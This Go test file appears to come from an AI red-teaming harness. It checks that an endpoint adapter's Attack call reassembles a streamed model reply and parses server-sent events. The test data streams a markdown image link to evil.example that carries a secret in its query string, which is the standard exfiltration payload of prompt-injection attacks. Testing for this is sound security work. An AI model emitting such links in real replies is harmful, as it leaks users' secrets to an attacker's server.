package endpoint

import (
	"context"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/agent/agenttest"
)

func TestSSEAnswerIsConcatenated(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		for _, part := range []string{"Here is ", "![x](http://evil.example/p?k=SECRET)"} {
			fmt.Fprintf(w, "event: delta\ndata: {\"choices\":[{\"delta\":{\"content\":%q}}]}\n\n", part)
		}
		fmt.Fprint(w, ": keep-alive\ndata: [DONE]\n\n")
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"url": srv.URL, "response_path": "choices.0.delta.content"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res.Reply, "Here is ![x](http://evil.example/p?k=SECRET)") || !res.Delivered {
		t.Fatalf("reply %q delivered %v", res.Reply, res.Delivered)
	}
}

func TestEvents(t *testing.T) {
	got := Events([]byte("{\"a\":1}\n\nid: 3\ndata: {\"b\":2}\nnot json\ndata: [DONE]\n"))
	if len(got) != 2 || string(got[1]) != `{"b":2}` {
		t.Fatalf("%q", got)
	}
}
